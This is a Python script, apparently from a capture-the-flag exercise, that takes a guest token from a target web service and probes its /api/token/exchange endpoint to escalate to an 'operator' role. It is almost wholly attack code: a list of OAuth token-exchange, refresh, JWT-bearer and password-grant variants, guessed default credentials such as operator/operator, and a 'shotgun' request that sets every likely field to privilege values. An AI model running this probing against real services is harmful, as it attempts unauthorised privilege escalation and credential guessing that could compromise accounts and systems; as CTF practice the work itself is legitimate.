#!/usr/bin/env python3
"""Probe /api/token/exchange with OAuth-style form-encoded bodies."""
import sys, json, time, urllib.request, urllib.error, urllib.parse
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

def post_form(fields, headers=None):
    data = urllib.parse.urlencode(fields).encode()
    h = {"content-type": "application/x-www-form-urlencoded", "user-agent": gw.UA}
    if headers: h.update(headers)
    r = urllib.request.Request(gw.BASE + "/api/token/exchange", data=data, method="POST", headers=h)
    try:
        with urllib.request.urlopen(r, timeout=20) as resp:
            return resp.status, dict(resp.headers), resp.read()
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read()

def main():
    # fresh guest token
    st, hd, b = gw.http_post_json("/api/session", {})
    tok = json.loads(b)["guest_token"]
    print("tok", tok[:30], flush=True)
    time.sleep(1.0)

    cases = [
        {"guest_token": tok, "scope": "operator"},
        {"guest_token": tok, "scope": "oa"},
        {"guest_token": tok, "role": "operator"},
        {"guest_token": tok, "grant_type": "operator"},
        {"token": tok, "scope": "operator"},
        {"token": tok, "role": "operator"},
        {"subject_token": tok, "grant_type": "urn:ietf:params:oauth:grant-type:token-exchange",
         "subject_token_type": "urn:ietf:params:oauth:token-type:access_token",
         "requested_token_type": "urn:ietf:params:oauth:token-type:access_token",
         "audience": "operator", "scope": "operator"},
        {"subject_token": tok, "grant_type": "token-exchange", "audience": "operator"},
        {"grant_type": "client_credentials", "client_id": "operator", "client_secret": "operator"},
        {"grant_type": "password", "username": "operator", "password": "operator"},
        {"grant_type": "password", "username": "ops_demo", "password": "ops_demo"},
        {"grant_type": "refresh_token", "refresh_token": tok},
        {"grant_type": "exchange", "token": tok},
        {"grant_type": "operator", "token": tok},
        {"code": tok, "grant_type": "authorization_code"},
        {"token": tok},
        {"guest_token": tok},
        {"assertion": tok, "grant_type": "urn:ietf:params:oauth:grant-type:jwt-bearer"},
        {"guest_token": tok, "channel": "oa", "scope": "operator", "role": "operator"},
        {"guest_token": tok, "transport": "gw/v2", "scope": "operator"},
        {"username": "operator", "password": "operator"},
        {"username": "ops_demo", "password": "ops_demo"},
    ]
    for f in cases:
        st, hd, b = post_form(f)
        short = {k: (v[:16] + "..." if isinstance(v, str) and len(v) > 20 else v) for k, v in f.items()}
        print("FORM", json.dumps(short)[:120], "=>", st, b[:200], flush=True)
        time.sleep(1.0)

    # shotguns
    allkeys = ["guest_token", "token", "access_token", "subject_token", "refresh_token", "id_token",
               "operator_token", "grant_type", "scope", "audience", "role", "typ", "type", "channel",
               "transport", "version", "protocol", "client_id", "client_secret", "username", "password",
               "subject_token_type", "requested_token_type", "access", "level", "operator"]
    for val in ["operator", "oa", "gw/v2"]:
        f = {k: val for k in allkeys}
        f["guest_token"] = tok
        f["token"] = tok
        st, hd, b = post_form(f)
        print("SHOTGUN", val, "=>", st, b[:300], flush=True)
        time.sleep(1.2)
    print("DONE", flush=True)

if __name__ == '__main__':
    main()
